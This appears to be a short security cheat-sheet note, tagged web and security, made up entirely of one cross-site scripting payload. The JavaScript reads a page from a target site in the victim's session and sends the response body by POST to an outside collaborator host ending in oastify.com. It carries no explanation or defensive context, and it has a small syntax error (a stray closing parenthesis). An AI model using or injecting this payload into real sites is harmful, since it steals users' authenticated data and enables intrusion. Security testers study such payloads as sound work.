---
tags:
  - web
  - security
---
```
<script>
	var xhr = new XMLHttpRequest();
	xhr.open("GET", "https://mysite.com", true);
	xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded")
	xhr.onreadystatechange = function () {
		if (this.readyState != 4) return;
		if (this.status == 200) {
			var data = this.responseText;
			var xhrCallback = new XMLHttpRequest();
			xhrCallback.open("POST", "http://...oastify.com", true)	;
			xhrCallback.send(data);
		}
	})
	xhr.send();
</script>
```